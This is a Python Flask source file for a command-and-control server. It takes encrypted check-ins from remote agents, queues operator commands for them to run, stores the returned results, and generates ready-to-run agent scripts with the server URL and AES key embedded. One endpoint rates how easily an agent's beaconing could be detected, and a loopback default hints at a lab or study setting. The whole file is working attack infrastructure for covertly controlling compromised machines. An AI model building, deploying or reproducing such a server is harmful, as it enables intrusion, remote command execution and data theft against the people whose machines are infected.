"""C2 server — encrypted HTTP check-in, command queue, web dashboard."""

import json
import sys
from datetime import datetime, timedelta
from pathlib import Path

from flask import Flask, jsonify, render_template, request

from server import db

_BASE = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(_BASE))

from common.crypto import decrypt, encrypt, key_as_b64, load_or_generate_key

app  = Flask(__name__, template_folder=str(_BASE / "templates"))
_KEY = None   # loaded at startup via create_app()


# ── Helpers ─────────────────────────────────────────────────────────────────

def agent_stale(last_seen_str, minutes: int = 2) -> bool:
    """Return True if agent has not checked in within *minutes*."""
    try:
        last = datetime.strptime(last_seen_str, "%Y-%m-%d %H:%M:%S")
        return datetime.utcnow() - last > timedelta(minutes=minutes)
    except (ValueError, TypeError):
        return True


def _encrypt_response(payload: dict) -> dict:
    """Wrap a response dict in an encrypted {"data": ...} envelope."""
    return {"data": encrypt(json.dumps(payload), _KEY)}


def _decrypt_request(body: dict):
    """
    Decrypt the 'data' field from an incoming request body.
    Returns the inner dict, or None on failure.
    """
    token = body.get("data")
    if not token:
        return None
    try:
        return json.loads(decrypt(token, _KEY))
    except Exception:
        return None


# ── Web pages ────────────────────────────────────────────────────────────────

@app.route("/")
def index():
    return render_template("dashboard.html")


@app.route("/agents")
def agents_page():
    return render_template("agents.html")


@app.route("/commands")
def commands_page():
    return render_template("commands.html")


@app.route("/create-agent")
def create_agent_page():
    return render_template("create_agent.html")


# ── C2 check-in (encrypted) ──────────────────────────────────────────────────

@app.route("/api/checkin", methods=["POST"])
def api_checkin():
    """
    Encrypted check-in endpoint.

    Request  (Agent → Server):
        POST /api/checkin
        Content-Type: application/json
        Body: {"data": "<base64(nonce || ciphertext || tag)>"}

    The ciphertext, when decrypted with the shared AES-256-GCM key, yields:
        {
          "agent_id": "<uuid>",
          "hostname": "<hostname>",
          "platform": "<os string>",
          "command_id": <int>  (optional — result of previous command),
          "result":    "<str>" (optional)
        }

    Response (Server → Agent):
        {"data": "<base64-encoded encrypted JSON>"}

    Decrypted response:
        {"status": "ok", "command": {"id": ..., "type": ..., "text": ...}}
        or
        {"status": "ok"}   (no pending command)

    Visible HTTP metadata (NOT encrypted):
        Method, URL, Host header, Content-Type header, response status code.
    """
    outer = request.get_json(force=True, silent=True) or {}
    inner = _decrypt_request(outer)

    if inner is None:
        return jsonify({"error": "Decryption failed or missing 'data' field"}), 400

    agent_id = inner.get("agent_id")
    if not agent_id:
        return jsonify({"error": "Missing agent_id in decrypted payload"}), 400

    ip = request.remote_addr or "unknown"

    # Update agent record
    db.upsert_agent(
        agent_id,
        inner.get("hostname", "unknown"),
        inner.get("platform", "unknown"),
        ip,
    )

    # Log beacon timestamp
    db.log_beacon(agent_id)

    # Store result from previous command (if any)
    if inner.get("result") is not None:
        db.store_result(
            inner.get("command_id"),
            agent_id,
            inner.get("result", ""),
        )

    # Deliver next queued command
    response_payload = {"status": "ok"}
    cmd = db.pop_queued_command(agent_id)
    if cmd:
        response_payload["command"] = {
            "id":   cmd["id"],
            "type": cmd["command_type"],
            "text": cmd["command_text"],
        }

    return jsonify(_encrypt_response(response_payload))


# ── Operator API ─────────────────────────────────────────────────────────────

@app.route("/api/agents", methods=["GET"])
def api_agents():
    agents = db.list_agents()
    for a in agents:
        a["online"] = not agent_stale(a.get("last_seen"))
    return jsonify(agents)


@app.route("/api/commands", methods=["GET"])
def api_commands():
    agent_id = request.args.get("agent_id")
    return jsonify(db.get_command_history(agent_id))


@app.route("/api/commands", methods=["POST"])
def api_queue_command():
    data         = request.get_json(force=True)
    agent_id     = data.get("agent_id")
    command_text = data.get("command_text", "").strip()
    if not agent_id or not command_text:
        return jsonify({"error": "agent_id and command_text required"}), 400
    cmd_id = db.queue_command(agent_id, command_text)
    return jsonify({"ok": True, "command_id": cmd_id})


@app.route("/api/beacon-stats/<agent_id>", methods=["GET"])
def api_beacon_stats(agent_id):
    """
    Return beacon timing statistics for a single agent.

    Response fields
    ---------------
    beacon_count          int   — total beacons logged for this agent
    intervals_used        int   — number of intervals used in calculation
    avg_interval          float — mean interval in seconds (intra-session only)
    std_dev               float — sample standard deviation of intervals
    min_interval          float — shortest observed interval
    max_interval          float — longest observed interval
    session_gaps_excluded int   — gaps > SESSION_GAP_THRESHOLD that were skipped
    risk                  str   — HIGH / MEDIUM / LOW / UNKNOWN (rule-based)

    Risk thresholds (rule-based statistical classification)
    -------------------------------------------------------
    std_dev < 0.5  → HIGH   (very regular beaconing → easy to detect)
    std_dev < 2.0  → MEDIUM
    std_dev >= 2.0 → LOW    (high variability → harder to detect)

    This is NOT a machine-learning model — it is a deterministic rule.
    """
    stats = db.compute_beacon_stats(agent_id)
    return jsonify(stats)


@app.route("/api/agent/generate", methods=["POST"])
def api_generate_agent():
    """
    Generate a ready-to-run agent script with embedded server URL,
    beacon interval, and AES-256-GCM key.
    """
    data       = request.get_json(force=True) or {}
    server_url = data.get("server_url", "http://127.0.0.1:8080")
    interval   = int(data.get("interval", 10))

    template_path = _BASE / "agent" / "agent_template.py"
    template      = template_path.read_text(encoding="utf-8")

    agent_code = (
        template
        .replace("{{SERVER_URL}}",      server_url)
        .replace("{{BEACON_INTERVAL}}", str(interval))
        .replace("{{AGENT_KEY_B64}}",   key_as_b64(_KEY))
    )
    return jsonify({"code": agent_code, "filename": "agent.py"})


# ── App factory ──────────────────────────────────────────────────────────────

def create_app():
    global _KEY
    db.init_db()
    _KEY = load_or_generate_key()
    print(f"[server] AES-256-GCM key loaded. Encryption active.")
    return app
